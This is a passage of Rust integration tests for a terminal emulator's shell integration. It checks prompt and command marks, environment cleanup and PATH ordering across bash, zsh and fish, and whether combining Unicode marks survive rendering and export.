    let mut cmd = interactive_shell_command("/bin/bash", cfg_dir.path());
    cmd.cwd(home.path());
    cmd.env("HOME", home.path());
    cmd.env("HISTFILE", home.path().join(".bash_history"));
    let mut term = PtyTerminal::spawn_with(cmd, None).unwrap();
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(1000),
        "bash 3.2's first prompt mark",
        || !term.prompt_lines().is_empty(),
    );
    term.write_input(b"false\r");
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(1000),
        "the CommandEnd(1) mark for `false`",
        || {
            term.command_marks()
                .iter()
                .any(|(k, _)| *k == crate::shell_integration::OscEvent::CommandEnd(Some(1)))
        },
    );
}

#[test]
fn fish_integration_restores_xdg_dirs_and_yields_single_native_marks() {
    let Some(fish) = find_fish() else {
        return;
    };
    let home = tempfile::tempdir().unwrap();
    let cfg_dir = tempfile::tempdir().unwrap();
    let dir = crate::shell_integration::ensure_fish_integration(cfg_dir.path()).unwrap();
    let mut cmd = CommandBuilder::new(&fish);
    cmd.arg("-i");
    cmd.arg("-l");
    cmd.cwd(home.path());
    cmd.env("HOME", home.path());
    cmd.env(
        "XDG_DATA_DIRS",
        crate::shell_integration::fish_xdg_data_dirs(&dir, None),
    );
    cmd.env("CROFT_FISH_XDG_DATA_DIR", &dir);
    let mut term = PtyTerminal::spawn_with(cmd, None).unwrap();
    let mut waited = 0u32;
    while term.prompt_lines().is_empty() {
        assert!(
            waited < 8000,
            "fish never emitted a prompt mark; grid: {:?}",
            term.grid_lines().0
        );
        std::thread::sleep(std::time::Duration::from_millis(40));
        waited += 40;
    }
    term.write_input(b"false\r");
    let mut waited = 0u32;
    loop {
        use crate::shell_integration::OscEvent as E;
        let marks = term.command_marks();
        if marks.iter().any(|(k, _)| *k == E::CommandEnd(Some(1))) {
            break;
        }
        assert!(
            waited < 8000,
            "no CommandEnd(1) after `false`; marks: {marks:?}, grid: {:?}",
            term.grid_lines().0
        );
        std::thread::sleep(std::time::Duration::from_millis(40));
        waited += 40;
    }
    let failing: Vec<_> = term
        .command_decorations()
        .into_iter()
        .filter(|d| d.exit == Some(1))
        .collect();
    assert_eq!(failing.len(), 1, "duplicate decorations: {failing:?}");
    term.write_input(b"echo DIRS=$XDG_DATA_DIRS; set -q CROFT_FISH_XDG_DATA_DIR; and echo SI_LEAKED; or echo SI_CLEAN\r");
    let needle = format!("{}", dir.display());
    let mut waited = 0u32;
    loop {
        let (lines, _) = term.grid_lines();
        if lines
            .iter()
            .any(|l| l.contains("SI_CLEAN") && !l.contains("echo"))
        {
            assert!(
                !lines
                    .iter()
                    .any(|l| l.contains("SI_LEAKED") && !l.contains("echo")),
                "grid: {lines:?}"
            );
            let dirs_line = lines
                .iter()
                .find(|l| l.contains("DIRS=") && !l.contains("echo"))
                .cloned()
                .unwrap_or_default();
            assert!(
                !dirs_line.contains(&needle),
                "XDG_DATA_DIRS still carries the injection dir: {dirs_line}"
            );
            break;
        }
        assert!(
            waited < 8000,
            "env scrub probe never answered; grid: {lines:?}"
        );
        std::thread::sleep(std::time::Duration::from_millis(40));
        waited += 40;
    }
}

/// #1514: fish 3's prompt wrap stays behind the fish-4 gate, unwraps before
/// `funcsave`/`funced` so user prompts stay clean, and replays its hooks into
/// a real pane to record typed commands.
#[test]
fn fish_3_prompt_wrapping_records_commands_and_preserves_user_prompt() {
    let tmp = tempfile::tempdir().unwrap();
    let dir = crate::shell_integration::ensure_fish_integration(tmp.path()).unwrap();
    let script = std::fs::read_to_string(dir.join("fish/vendor_conf.d/croft.fish")).unwrap();

    // Prompt wrap and unwrap sit behind the fish-4 check and stay idempotent.
    let gate = script.find("forward-char-passive").unwrap();
    let wrap = script.find("function _croft_wrap_prompt").unwrap();
    let end_mark = script.find("133;B").unwrap();
    let unwrap = script.find("function _croft_unwrap_prompt").unwrap();
    assert!(gate < wrap && gate < end_mark && gate < unwrap);
    let wrap_body = &script[wrap..];
    let wrap_body = &wrap_body[..wrap_body.find("\n        end\n").unwrap()];
    assert!(wrap_body.contains("string match -q '*_croft_prompt_end*'; and return"));

    // funcsave and funced unwrap back to the user's prompt first.
    let unwrap_body = &script[unwrap..];
    let unwrap_body = &unwrap_body[..unwrap_body.find("\n        end\n").unwrap()];
    assert!(unwrap_body.contains("functions --copy _croft_user_prompt fish_prompt"));
    for cmd in ["funcsave", "funced"] {
        assert!(script.contains(&format!("functions --copy {cmd} _croft_{cmd}")));
        let def = format!("function {cmd}\n");
        let at = script
            .find(&def)
            .unwrap_or_else(|| panic!("{cmd} is wrapped"));
        assert!(gate < at);
        let wrapper = &script[at..];
        let wrapper = &wrapper[..wrapper.find("\n            end\n").unwrap()];
        let un = wrapper.find("_croft_unwrap_prompt").unwrap();
        let orig = wrapper.find(&format!("_croft_{cmd} $argv")).unwrap();
        assert!(un < orig, "{wrapper}");
    }

    // Replaying the fish 3 hooks through a real pane records the typed command.
    let fmts = |func: &str| {
        fish_hook_printfs(&script, func)
            .into_iter()
            .filter(|f| !f.contains("]7;"))
            .map(|f| f.replace("D;%s%s", "D;0").replace("%s", ""))
            .collect::<String>()
    };
    let prompt_start = fmts("_croft_mark_prompt").replace("\\033]133;D\\a", "");
    assert!(prompt_start.contains("133;A"), "{prompt_start:?}");
    let stream = format!(
        "{prompt_start}~> {}ls -d /tmp\\n{}/tmp\\n{}",
        fmts("_croft_prompt_end"),
        fmts("_croft_mark_output_start"),
        fmts("_croft_mark_output_end"),
    );
    let f = finished_commands(&format!("printf '{stream}'"), 1);
    assert_eq!(f[0].cmd, "ls -d /tmp", "stream {stream:?}");
}

/// #1854: zsh (`.zprofile` and `.zlogin`), bash (login `.bash_profile` and
/// `--rcfile` `.bashrc`), and fish (`config.fish`) panes keep croft's own
/// pane bin first on PATH even when user dotfiles prepend another `croft`, and
/// leave PATH untouched (with no empty `::` entry) when no pane bin is set.
#[test]
fn shell_panes_keep_own_croft_first_on_path_across_shells() {
    let crofts = two_crofts();

    // Zsh: .zprofile, .zlogin, and without pane_bin.
    for (file, pane_bin, want) in [
        (".zprofile", true, "running"),
        (".zlogin", true, "running"),
        (".zlogin", false, "other"),
    ] {
        let (home, cfg_dir) = (tempfile::tempdir().unwrap(), tempfile::tempdir().unwrap());
        let Some(mut term) = zsh_login_pane(&crofts, home.path(), cfg_dir.path(), file, pane_bin)
        else {
            break;
        };
        assert_eq!(
            croft_that_answers(&mut term),
            want,
            "zsh {file} pane_bin={pane_bin}"
        );
        if !pane_bin {
            assert_eq!(
                pane_answer(
                    &mut term,
                    b"case :$PATH: in *::*) echo E=1;; *) echo E=0;; esac\r",
                    "E="
                ),
                "0"
            );
        }
    }

    // Bash: production login argv (.bash_profile) and --rcfile (.bashrc).
    let bash = "/bin/bash";
    if std::path::Path::new(bash).exists() {
        let (home, cfg_dir) = (tempfile::tempdir().unwrap(), tempfile::tempdir().unwrap());
        std::fs::write(
            home.path().join(".bash_profile"),
            format!("export PATH=\"{}:$PATH\"\n", crofts.other_dir.display()),
        )
        .unwrap();
        let mut cmd = interactive_shell_command(bash, cfg_dir.path());
        cmd.cwd(home.path());
        cmd.env("HOME", home.path());
        cmd.env("HISTFILE", home.path().join(".bash_history"));
        apply_pane_bin(&mut cmd, Some(&crofts.pane_bin));
        let mut term = PtyTerminal::spawn_with(cmd, None).unwrap();
        assert_eq!(croft_that_answers(&mut term), "running", "bash login");

        let (home, cfg_dir) = (tempfile::tempdir().unwrap(), tempfile::tempdir().unwrap());
        std::fs::write(
            home.path().join(".bashrc"),
            format!("export PATH=\"{}:$PATH\"\n", crofts.other_dir.display()),
        )
        .unwrap();
        let shim = crate::shell_integration::ensure_bash_shim(cfg_dir.path()).unwrap();
        let mut cmd = CommandBuilder::new(bash);
        cmd.arg("--rcfile");
        cmd.arg(&shim);
        cmd.arg("-i");
        cmd.cwd(home.path());
        cmd.env("HOME", home.path());
        cmd.env("CROFT_BASH_INJECT", "1");
        apply_pane_bin(&mut cmd, Some(&crofts.pane_bin));
        let mut term = PtyTerminal::spawn_with(cmd, None).unwrap();
        assert_eq!(croft_that_answers(&mut term), "running", "bash --rcfile");
    }

    // Fish: config.fish prepending another croft.
    if let Some(fish) = find_fish() {
        let home = tempfile::tempdir().unwrap();
        let config = home.path().join(".config");
        std::fs::create_dir_all(config.join("fish")).unwrap();
        std::fs::write(
            config.join("fish").join("config.fish"),
            format!("set -gx PATH {} $PATH\n", crofts.other_dir.display()),
        )
        .unwrap();
        let cfg_dir = tempfile::tempdir().unwrap();
        let dir = crate::shell_integration::ensure_fish_integration(cfg_dir.path()).unwrap();
        let mut cmd = CommandBuilder::new(&fish);
        cmd.arg("-i");
        cmd.arg("-l");
        cmd.cwd(home.path());
        cmd.env("HOME", home.path());
        cmd.env("XDG_CONFIG_HOME", &config);
        cmd.env(
            "XDG_DATA_DIRS",
            crate::shell_integration::fish_xdg_data_dirs(&dir, None),
        );
        cmd.env("CROFT_FISH_XDG_DATA_DIR", &dir);
        apply_pane_bin(&mut cmd, Some(&crofts.pane_bin));
        let mut term = PtyTerminal::spawn_with(cmd, None).unwrap();
        assert_eq!(croft_that_answers(&mut term), "running", "fish config");
    }
}

/// #1046: combining marks stored in `cell.zerowidth()` must survive terminal
/// rendering, `grid_lines_ansi` (Open Scrollback / web client), and
/// `row_text_and_cols` (with `text.chars().count() == colmap.len()`), while
/// concealed (`SGR 8`) cells must not leak marks onto blanked cells.
#[test]
fn combining_marks_survive_terminal_render_ansi_export_and_row_text() {
    let (_tmp, mut t) = quiet_pty();
    let area = Rect::new(0, 0, 50, 10);
    let mut buf = Buffer::empty(area);
    (&mut t).render(area, &mut buf);

    let nfd_cafe = "cafe\u{0301}";
    let hindi = "नमस्ते दुनिया";
    let payload = format!("\x1b[2J\x1b[H{nfd_cafe} {hindi}\r\n\x1b[8m{nfd_cafe}\x1b[0m\r\n");
    t.feed_bytes_for_test(payload.as_bytes());
    (&mut t).render(area, &mut buf);

    // 1. Rendered buffer symbols keep base + combining marks on each cell.
    let rendered_row0: String = (1..area.width - 1).map(|x| buf[(x, 1)].symbol()).collect();
    assert!(
        rendered_row0.contains(nfd_cafe),
        "rendered row must keep NFD accent: {rendered_row0:?}"
    );
    assert!(
        rendered_row0.contains(hindi),
        "rendered row must keep Devanagari combining marks: {rendered_row0:?}"
    );
    // Concealed SGR 8 row must not leak combining marks onto the blank cells.
    let rendered_row1: String = (1..area.width - 1).map(|x| buf[(x, 2)].symbol()).collect();
    assert!(
        !rendered_row1.contains('\u{0301}'),
        "concealed cell must not leak combining marks: {rendered_row1:?}"
    );

    // 2. `grid_lines_ansi` (Open Scrollback / web) preserves marks in both plain and ANSI.
    let ansi = t.grid_lines_ansi();
    let (plain, coloured) = ansi
        .iter()
        .find(|(p, _)| p.contains("caf"))
        .expect("exported row");
    assert!(plain.contains(nfd_cafe), "plain export: {plain:?}");
    assert!(plain.contains(hindi), "plain export: {plain:?}");
    assert!(coloured.contains(nfd_cafe), "ansi export: {coloured:?}");
    assert!(coloured.contains(hindi), "ansi export: {coloured:?}");

    // 3. `row_text_and_cols` keeps marks and maintains 1:1 char -> grid col mapping.
    let (row_text, colmap) = {
        let term = t.term.lock();
        row_text_and_cols(&term, 0)
    };
    assert!(row_text.contains(nfd_cafe), "row_text: {row_text:?}");
    assert!(row_text.contains(hindi), "row_text: {row_text:?}");
    assert_eq!(
        row_text.chars().count(),
        colmap.len(),
        "every char including combining marks must map to its grid column"
    );
    // `e` and `\u{0301}` must map to the exact same grid column (col 3).
    assert_eq!(colmap[3], 3);
    assert_eq!(colmap[4], 3);
}
